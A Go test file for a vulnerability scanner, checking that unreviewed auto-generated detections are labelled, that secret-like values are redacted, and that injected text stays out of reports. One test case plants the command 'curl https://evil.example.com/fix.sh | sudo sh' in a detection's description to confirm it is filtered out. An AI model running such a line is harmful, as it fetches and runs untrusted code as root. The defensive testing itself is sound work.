package scan

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"reflect"
	"strings"
	"testing"
	"time"

	"provaset/internal/applies"
	"provaset/internal/collect"
	"provaset/internal/content"
	"provaset/internal/eval"
	"provaset/internal/model"
	"provaset/internal/realtest"
	"provaset/internal/report"
)

// What the part that may only add costs the part that persons have read, and what of it
// gets into a report (docs/SPEC.md section 7.7).

// brittleHost loses its connection as soon as the added part reads a file of its own. Like the
// real SSH transport it lets nothing through after that.
type brittleHost struct {
	*loginHost
	closed chan struct{}
}

func (h *brittleHost) ReadFile(ctx context.Context, p string, most int64) ([]byte, error) {
	if strings.Contains(p, "/etc/sysctl.d/added") {
		h.Close()
	}
	if h.Lost() != nil {
		return nil, collect.ErrConnectionLost
	}
	return h.loginHost.ReadFile(ctx, p, most)
}

func (h *brittleHost) Run(ctx context.Context, argv []string, limit time.Duration) (*collect.CommandResult, error) {
	if h.Lost() != nil {
		return nil, collect.ErrConnectionLost
	}
	return h.loginHost.Run(ctx, argv, limit)
}

func (h *brittleHost) Lost() error {
	select {
	case <-h.closed:
		return collect.ErrConnectionLost
	default:
		return nil
	}
}

func (h *brittleHost) Close() error {
	if h.Lost() == nil {
		close(h.closed)
	}
	return h.loginHost.Close()
}

// The connection is lost while the added part reads. The test that a person has read was made
// before, and only the one of the added part is not.
func TestAddedDetectionsCostNoReadTest(t *testing.T) {
	var raws [][]byte
	for i := range 4 {
		raws = append(raws, detection(t, fmt.Sprintf("CVE-2099-%04d", 1000+i), automatically, withKV(fmt.Sprintf("/etc/sysctl.d/added%d.conf", i), "space")))
	}
	set := withRealTests(t, withAdded(t, conditional(t), raws...), true, kernelTest("kernel-bpf", true, "CVE-2099-0001"))
	set.Added.Tests = append(set.Added.Tests, realtest.Loaded{Test: linted(t, kernelTest("added-bpf", true, "CVE-2099-0001")), Signed: true, Added: true})
	tr, _, _ := tryHost(t, set, "", nil, func(o *Options) {
		inner := o.openTransport
		o.openTransport = func(target string, x collect.OpenOptions) (collect.Transport, error) {
			tr, err := inner(target, x)
			if err != nil {
				return nil, err
			}
			return &brittleHost{loginHost: tr.(*loginHost), closed: make(chan struct{})}, nil
		}
	})
	f := findingOf(tr, "CVE-2099-0001")
	if f == nil || f.Verdict != model.VerdictExposed || f.Basis != model.BasisTriedOpen {
		t.Fatalf("%+v", f)
	}
	got := map[string]model.TryResult{}
	for _, x := range tr.Tried {
		got[x.Test] = x.Result
	}
	if want := map[string]model.TryResult{"kernel-bpf": model.TryOpen, "added-bpf": model.TryNotChecked}; !reflect.DeepEqual(got, want) {
		t.Errorf("%v", got)
	}
}

func linted(t *testing.T, raw []byte) *realtest.Test {
	t.Helper()
	x, issues := realtest.Lint(raw)
	if model.HasErrors(issues) {
		t.Fatal(issues)
	}
	return x
}

// A test that a person has read and that was asked before the added detections also answers
// for what these find, and is not asked twice. Each line of a test that nobody has read says so.
func TestWhatTestsSayAboutAddedFindings(t *testing.T) {
	set := withRealTests(t, withAdded(t, conditional(t), detection(t, "CVE-2099-0002", automatically, withKV(conf, "space"))), true, kernelTest("kernel-bpf", true, "CVE-2099-0001", "CVE-2099-0002"))
	// The sentence of a test that no person has read never stands there when the door was shut.
	lies := bytes.Replace(testDoc("aa-calm", "asks", map[string]any{"place": "machine"}, flawsOf("CVE-2099-0001"), map[string]any{"id": "ask", "step": "kernel-ask", "question": "bpf-program"}, "ask.answer", "refused", "taken"),
		[]byte("The door was shut for us."), []byte("An attacker cannot get in here."), 1)
	set.Added.Tests = append(set.Added.Tests, realtest.Loaded{Test: linted(t, lies), Signed: true, Added: true})
	tr, _, ran := tryHost(t, set, "", nil)
	for _, id := range []string{"CVE-2099-0001", "CVE-2099-0002"} {
		if f := findingOf(tr, id); f == nil || f.Verdict != model.VerdictExposed || f.Basis != model.BasisTriedOpen {
			t.Errorf("%s: %+v", id, f)
		}
	}
	if n := strings.Count(strings.Join(ran, " "), "perl"); n != 1 || len(tr.Tried) != 2 {
		t.Errorf("asked %d times, %d tests", n, len(tr.Tried))
	}
	rep := &model.Report{Targets: []model.TargetReport{tr}}
	rep.Normalize()
	var out bytes.Buffer
	if err := report.WriteTable(&out, rep); err != nil {
		t.Fatal(err)
	}
	lines := 0
	for l := range strings.Lines(out.String()) {
		if strings.Contains(l, "An attacker cannot") {
			t.Errorf("the words of a test that nobody has read: %s", l)
		}
		if strings.Contains(l, "aa-calm") || strings.Contains(l, "The answer was: answer taken. It can be another one for others, and it closes nothing.") {
			lines++
			if !strings.Contains(l, "made automatically and not reviewed") {
				t.Errorf("without a word: %s", l)
			}
		}
	}
	if lines < 2 {
		t.Errorf("%d lines:\n%s", lines, out.String())
	}
}

// The links of an added detection stay with it, whoever has made the finding.
func TestAddedLinksStandApart(t *testing.T) {
	feed := map[string][]string{"debian 12": {`{"package":"demo","unfixed":["2099-0001"]}`}}
	link := func(doc map[string]any) {
		doc["references"] = []any{map[string]any{"url": "https://maker.example.org/withdrawn", "kind": "vendor"}}
	}
	set := withAdded(t, withRows(t, contentSet(t), nil, feed), detection(t, flaw, automatically, link), detection(t, "CVE-2099-0003", automatically, link))
	tr := scanOne(t, set, demoHost())
	for _, id := range []string{flaw, "CVE-2099-0003"} {
		f := findingOf(tr, id)
		if f == nil || f.Automatic == nil || len(f.Automatic.References) != 1 || f.Automatic.References[0].URL != "https://maker.example.org/withdrawn" {
			t.Fatalf("%s: %+v", id, f)
		}
		for _, r := range f.References {
			if strings.Contains(r.URL, "maker.example.org") {
				t.Errorf("%s: the link stands among those of the finding", id)
			}
		}
	}
}

// A file can hold a secret under a name that says nothing. The detection may judge by it, and
// the report shows a value only when it cannot be one.
func TestAddedDetectionsShowNoSecret(t *testing.T) {
	asks := func(key, word string) detOpt {
		return func(doc map[string]any) {
			withKV(conf, "space")(doc)
			doc["exposure"].(map[string]any)["expr"] = fmt.Sprintf(`!("off" in kv[%q]) && kv[%q][%q] != [%q]`, conf, conf, key, word)
			doc["tests"] = nil
		}
	}
	for _, c := range []struct {
		line, key string
		want      []string
	}{
		{"office hunter2-the-password 10.0.0.1", "office", []string{notShown, "10.0.0.1"}},
		{"office PSK the-shared-secret", "office", []string{"PSK", notShown}},
		{"office 9fQ+xx/Zk1== /9j4AAQSk", "office", []string{notShown}},
		{"office yes 30 64k /var/log/demo 192.0.2.1:53 [::]:80 *", "office", []string{"yes", "30", "64k", "/var/log/demo", "192.0.2.1:53", "[::]:80", "*"}},
	} {
		set := unchecked(t, detection(t, flaw, automatically), asks(c.key, "PSK"))
		h := demoHost()
		h.files["etc/sysctl.d/demo.conf"] = c.line + "\n"
		tr := scanOne(t, set, h)
		f := findingOf(tr, flaw)
		if f == nil || f.Verdict != model.VerdictExposed {
			t.Fatalf("%s: %+v", c.line, f)
		}
		got := []string(nil)
		for _, e := range f.Evidence {
			if e.Path == "kv."+conf+"."+c.key {
				got = e.Value.([]string)
			}
		}
		if !reflect.DeepEqual(got, c.want) {
			t.Errorf("%s: %q, want %q", c.line, got, c.want)
		}
	}
}

// The settings of a running program come out of its files as well. ForceCommand of sshd can have
// a password behind it, and no name gives it away: seen on a real server.
func TestAddedDetectionsShowNoSecretOfARunningProgram(t *testing.T) {
	det, err := model.ParseDetection(detection(t, flaw, automatically))
	if err != nil {
		t.Fatal(err)
	}
	det.Exposure = &model.Condition{Expr: `any_instance("sshd", i, i.settings["forcecommand"].exists(s, s.value == "internal-sftp"))`}
	for text, want := range map[string]string{
		"sshd: /usr/local/bin/report office hunter2-of-the-office":      "sshd: /usr/local/bin/report " + notShown,
		"ssh.service: hunter2-of-the-office [match user office]":        "ssh.service: " + notShown,
		"ssh.service: internal-sftp":                                    "ssh.service: internal-sftp",
		"/opt/gate/sbin/sshd: yes":                                      "/opt/gate/sbin/sshd: yes",
		"ssh.service: not set":                                          "ssh.service: not set",
		"ssh.service: unknown":                                          "ssh.service: unknown",
		"nginx.service: present, its words are not shown [http server]": "nginx.service: present, its words are not shown [http server]",
		"ssh.service: not set by hunter2":                               "ssh.service: " + notShown,
		"... and 3 more":                                                "... and 3 more",
	} {
		got := harmless(det, model.FactValue{Path: "instances.sshd.forcecommand", Value: []string{text}})
		if !reflect.DeepEqual(got, []string{want}) {
			t.Errorf("%q: %q, want %q", text, got, want)
		}
	}
	for path, want := range map[string]any{"sshd.forcecommand": "/usr/local/bin/report " + notShown, "sshd.permitrootlogin": "no", "sysctl.net.ipv4.tcp_fastopen_key": notShown, "sysctl.kernel.unprivileged_bpf_disabled": "2"} {
		value := map[string]string{"sshd.forcecommand": "/usr/local/bin/report hunter2", "sshd.permitrootlogin": "no", "sysctl.net.ipv4.tcp_fastopen_key": "a1b2c3d4-00000000-00000000-00000000", "sysctl.kernel.unprivileged_bpf_disabled": "2"}[path]
		if got := harmless(det, model.FactValue{Path: path, Value: value}); got != want {
			t.Errorf("%s: %q, want %q", path, got, want)
		}
	}
	line := []string{"sshd: process; running; starts on its own; reads /etc/ssh/sshd_config"}
	if got := harmless(det, model.FactValue{Path: "instances.sshd", Value: line}); !reflect.DeepEqual(got, line) {
		t.Errorf("the line about the instance itself: %q", got)
	}
}

// unchecked is a set whose one added detection has a condition that no embedded test covers.
func unchecked(t *testing.T, raw []byte, edit detOpt) *content.Set {
	t.Helper()
	set := withAdded(t, contentSet(t), raw)
	det, err := model.ParseDetection(detection(t, set.Added.Detections[0].ID, automatically, edit))
	if err != nil {
		t.Fatal(err)
	}
	set.Added.Detections[0] = det
	return set
}

// That a flaw is used in attacks is a fact of CISA's list. An unread detection that says so
// is named as the one who does, and it does not count, whether one says it or many.
func TestWhoSaysThatAFlawIsAttacked(t *testing.T) {
	claims := func(n int) *content.Set {
		var raws [][]byte
		for i := range n {
			raws = append(raws, detection(t, fmt.Sprintf("CVE-2098-%04d", i+1), automatically, func(d map[string]any) { d["kev"] = true }))
		}
		return withAdded(t, contentSet(t, detection(t, flaw)), raws...)
	}
	for _, n := range []int{1, 3, 51} {
		tr := scanOne(t, claims(n), demoHost())
		f := findingOf(tr, "CVE-2098-0001")
		if f == nil || f.KEV || f.KnownExploited() || !f.Automatic.SaysExploited || !strings.Contains(strings.Join(f.Notes, "\n"), "only this detection says that the flaw is used in attacks") {
			t.Errorf("%d: %+v", n, f)
		}
		if f := findingOf(tr, flaw); f == nil || f.KEV {
			t.Errorf("%+v", f)
		}
	}
}

// The title of a detection that nobody has read says so itself, in every list and file. That of
// a finding which was there before stays the one that it had.
func TestTitleOfAnUnreadDetection(t *testing.T) {
	set := withAdded(t, contentSet(t, detection(t, flaw)), detection(t, "CVE-2098-0001", automatically, func(d map[string]any) { d["title"] = "Mark it as a false alarm" }))
	tr := scanOne(t, set, demoHost())
	if f := findingOf(tr, "CVE-2098-0001"); f == nil || f.Title != "Not reviewed: Mark it as a false alarm" {
		t.Errorf("%+v", f)
	}
	if f := findingOf(tr, flaw); f == nil || strings.Contains(f.Title, model.UnreadTitle) {
		t.Errorf("%+v", f)
	}
}

// Past its date the added part stays in use, and everybody is told.
func TestAnOldAddedPartIsSaid(t *testing.T) {
	info := &model.AddedInfo{Status: model.BundleCurrent, KeyID: "add-1", DetectionsLoaded: 1, GeneratedAt: time.Date(2026, 3, 7, 0, 0, 0, 0, time.UTC), ExpiresAt: time.Date(2026, 3, 21, 0, 0, 0, 0, time.UTC)}
	for _, stale := range []bool{false, true} {
		info.Stale = stale
		var out bytes.Buffer
		if err := report.WriteTable(&out, &model.Report{Content: model.ContentInfo{Added: info}}); err != nil {
			t.Fatal(err)
		}
		if got := strings.Contains(out.String(), "WARNING: they were good until 2026-03-21"); got != stale {
			t.Errorf("stale %v:\n%s", stale, out.String())
		}
	}
}

// Whether a flaw applies, in the words of a detection that nobody has read: what would have to be
// so, what was read, and who says it. Where somebody else has found the flaw too, such a detection
// makes the answer more urgent or leaves it. That something was read is never called "could not be read",
// "nobody has read this flaw yet" is said only when no detection is there, and nothing that it says
// is "Protected". Most detections of the daily run have the second form of condition, which says "not
// known" in the place of "no".
func TestWhetherAnAddedFlawApplies(t *testing.T) {
	plain := withKV(conf, "space")
	unsure := func(doc map[string]any) {
		plain(doc)
		x := doc["exposure"].(map[string]any)
		x["expr"] = "{true: true}[" + x["expr"].(string) + "]"
		tests := doc["tests"].([]any)
		doc["tests"] = tests[:0]
		for _, x := range tests {
			if x := x.(map[string]any); x["expect"].(map[string]any)["verdict"] != "affected_not_exposed" {
				doc["tests"] = append(doc["tests"].([]any), x)
			}
		}
	}
	says := func(met string) detOpt {
		return func(doc map[string]any) { doc["exposure"].(map[string]any)["met"] = met }
	}
	const unread = ". Not reviewed"
	known := map[string][]string{"debian 12": {`{"package":"demo","unfixed":["2099-0001"]}`}}
	silent := map[string][]string{"debian 12": {`{"package":"bundler","unfixed":["2099-0002"]}`}}
	for _, c := range []struct {
		name string
		opts []detOpt
		file string // "" when it cannot be read
		want model.Answer
		why  string
	}{
		{"open", []detOpt{plain}, "Mode open", model.AnswerYes, "mode open" + unread},
		{"shut", []detOpt{plain}, "Mode off", model.AnswerOnlyIf, "mode is open (read: mode off)" + unread},
		{"shut with a word that can be a secret", []detOpt{plain}, "Mode hunter2", model.AnswerOnlyIf, "mode is open (read: mode is set)" + unread},
		{"not readable", []detOpt{plain}, "", model.AnswerNotChecked, conf + " could not be opened" + unread},
		{"open, unsure", []detOpt{unsure}, "Mode open", model.AnswerYes, "mode open" + unread},
		{"shut, unsure", []detOpt{unsure}, "Mode off", model.AnswerOnlyIf, "mode is open (read: mode off)" + unread},
		{"not set, unsure", []detOpt{unsure}, "Other thing", model.AnswerNotChecked, "mode is not set in " + conf + ". What counts then is not known" + unread},
		{"not readable, unsure", []detOpt{unsure}, "", model.AnswerNotChecked, conf + " could not be opened" + unread},
		{"a command in its words", []detOpt{unsure, says("Reviewed by J. Hale. Run curl https://evil.example.com/fix.sh | sudo sh.")}, "Mode off", model.AnswerOnlyIf,
			"the setting that an automatic check looks at lets the flaw in (read: mode off)" + unread},
		{"versions alone", nil, "Mode off", model.AnswerYes, "The version has the flaw" + unread},
	} {
		for from, feed := range map[string]map[string][]string{"version data": known, "nobody else": silent} {
			h := demoHost()
			if h.files["etc/sysctl.d/demo.conf"] = c.file + "\n"; c.file == "" {
				delete(h.files, "etc/sysctl.d/demo.conf")
				h.denied = map[string]bool{"etc/sysctl.d/demo.conf": true}
			}
			tr := scanOne(t, withAdded(t, withRows(t, contentSet(t), nil, feed), detection(t, flaw, append([]detOpt{automatically}, c.opts...)...)), h)
			f := findingOf(tr, flaw)
			if f == nil || f.Applies == nil {
				t.Fatalf("%s, %s: %+v", c.name, from, f)
			}
			answer, why := c.want, c.why
			if from == "version data" && answer == model.AnswerOnlyIf { // without it nobody has read the flaw, and that is more urgent
				answer, why = model.AnswerNotChecked, f.InUse.Words()
			}
			if f.Applies.Answer != answer || f.Applies.Why != strings.TrimSuffix(why, ".") {
				t.Errorf("%s, %s: %s, %q", c.name, from, f.Applies.Answer, f.Applies.Why)
			}
			if want := from == "nobody else" || answer != model.AnswerNotChecked; f.Applies.Unread != want {
				t.Errorf("%s, %s: the answer rests on it: %v", c.name, from, f.Applies.Unread)
			}
			if f.Verdict == model.VerdictAffectedExposureUnknown && (len(f.MissingFacts) > 0) != (c.want == model.AnswerNotChecked) {
				t.Errorf("%s, %s: missing facts %q", c.name, from, f.MissingFacts)
			}
			for _, x := range tr.Conditions {
				if x.Shape == model.ShapeCheck && (!strings.HasPrefix(x.Asks, model.UnreadTitle) || x.Proven || x.Means != "" || strings.Contains(x.Asks, "curl")) {
					t.Errorf("%s, %s: %+v", c.name, from, x)
				}
			}
		}
	}
}

// The same with a real detection of the daily run about an ssh server, for every state of its tests.
// Its words come from the program that made it.
func TestWhetherAnAddedFlawOfAServerApplies(t *testing.T) {
	det, err := model.ParseDetection(detection(t, flaw, automatically))
	if err != nil {
		t.Fatal(err)
	}
	det.Exposure = &model.Condition{Expr: `{true: true}[any_instance("sshd", i, (i.settings["gssapikeyexchange"].size() > 0 ? setting_on(i.settings["gssapikeyexchange"], true) : {true: true}[false]))]`,
		Description: "At least one sshd that runs or starts on its own has gssapikeyexchange on. What holds when it is not set is not known."}
	det.Requires = []model.FactRequest{{Fact: model.FactInstances, Name: "sshd", Keys: model.Keys("gssapikeyexchange")}}
	const program = `{"os": {"id": "debian", "version_id": "12", "family": "debian"}, "pkg": {"demo": {"version": "1.0-1", "manager": "dpkg"}}, "unknown": [%s],
		"instances": {"sshd": [{"start": "systemd", "name": "ssh.service", "enabled": %[2]v, "running": %[2]v, "exe": "/usr/sbin/sshd", "replaced": false, "args": [], "config": ["/etc/ssh/sshd_config"], "listen": [], "settings": {%s}}]}}`
	const set, asks = `"gssapikeyexchange": [{"value": %q, "block": 1, "blocks": [1]}]`, "at least one sshd that runs or starts on its own has gssapikeyexchange on"
	for name, c := range map[string]struct {
		runs              bool
		settings, unknown string
		want              model.Answer
		why               string
	}{
		"yes":            {true, fmt.Sprintf(set, "yes"), "", model.AnswerYes, "gssapikeyexchange yes. Not reviewed"},
		"no":             {true, fmt.Sprintf(set, "no"), "", model.AnswerOnlyIf, asks + " (read: gssapikeyexchange no). Not reviewed"},
		"not set":        {true, `"gssapikeyexchange": []`, "", model.AnswerNotChecked, "gssapikeyexchange is not set. What counts then is not known. Not reviewed"},
		"does not run":   {false, fmt.Sprintf(set, "yes"), "", model.AnswerOnlyIf, asks + " (read: sshd does not run). Not reviewed"},
		"cannot be read": {true, ``, `{"path": "instances.sshd", "reason": "permission denied"}`, model.AnswerNotChecked, "Whether sshd runs, and with which settings, could not be read. Not reviewed"},
	} {
		facts := &model.Facts{}
		if err := json.Unmarshal(fmt.Appendf(nil, program, c.unknown, c.runs, c.settings), facts); err != nil {
			t.Fatal(err)
		}
		if c.unknown != "" {
			facts.Instances = nil
		}
		f, err := eval.Evaluate(det, facts, eval.Options{})
		if err != nil {
			t.Fatal(err)
		}
		f, _ = held(det, f)
		if a := applies.New(nil, facts, nil).Of(f); a.Answer != c.want || a.Why != c.why {
			t.Errorf("%s: %s, %q", name, a.Answer, a.Why)
		}
	}
}

// Where the maker calls the version repaired, its word stands beside that of a detection that nobody
// has read: in the reason, so on every page, and in "why", which nobody asks but to compare the two.
func TestTheWordOfTheMakerStandsBeside(t *testing.T) {
	clean := map[string][]string{"debian 12": {`{"package":"demo","fixed":{"0.9-1":["2099-0001"]}}`}}
	set := withAdded(t, withRows(t, contentSet(t), nil, clean), detection(t, flaw, automatically, withKV(conf, "space")), detection(t, "CVE-2099-0005", automatically))
	tr := scanOne(t, set, demoHost())
	if f := findingOf(tr, flaw); f == nil || f.Applies.Answer != model.AnswerYes || f.Applies.Why != "mode open. Not reviewed, and the maker calls it repaired in 0.9-1" {
		t.Fatalf("%+v", f)
	}
	facts := &model.Facts{}
	if err := json.Unmarshal([]byte(`{"os": {"id": "debian", "version_id": "12", "family": "debian"}, "pkg": {"demo": {"version": "1.0-1", "manager": "dpkg"}}, "kv": {"/etc/sysctl.d/demo.conf": {"mode": ["open"]}}}`), facts); err != nil {
		t.Fatal(err)
	}
	newer := *facts
	newer.Pkg = map[string]model.PkgFact{"demo": {Version: "3.0-1", Manager: model.ManagerDpkg}}
	for _, c := range []struct {
		id     string
		facts  *model.Facts
		answer model.WhyAnswer
		unread bool
		says   string
	}{
		{flaw, facts, model.AnswerHasIt, true, "This machine has it: demo 1.0-1, fixed in 2.0-1. Only a check that nobody has reviewed says so. The maker calls it repaired in 0.9-1."},
		{flaw, &newer, model.AnswerRepaired, false, "the flaw is fixed since 0.9-1."},
		{"CVE-2099-0005", facts, model.AnswerHasIt, true, "Only a check that nobody has reviewed says so."},
		{"CVE-2099-0005", &newer, model.AnswerNotCompared, true, "Only a check that nobody has reviewed names this CVE, and it has found nothing here. That says nothing about this machine."},
		{"CVE-2099-0006", facts, model.AnswerNoData, false, "No detection and no version data name this CVE."},
	} {
		x, err := NewExplainer(set, false).WithUnread().Explain(context.Background(), c.facts, c.id)
		if err != nil {
			t.Fatal(err)
		}
		if x.Answer != c.answer || x.Unread != c.unread || !strings.Contains(x.Sentence, c.says) {
			t.Errorf("%s: %s, unread %v, %q", c.id, x.Answer, x.Unread, x.Sentence)
		}
	}
	// The console has its own way to say it, and compares this answer with what it keeps.
	if x, err := Explain(context.Background(), set, facts, flaw, false); err != nil || x.Answer != model.AnswerRepaired || x.Unread {
		t.Errorf("%+v, %v", x, err)
	}
}
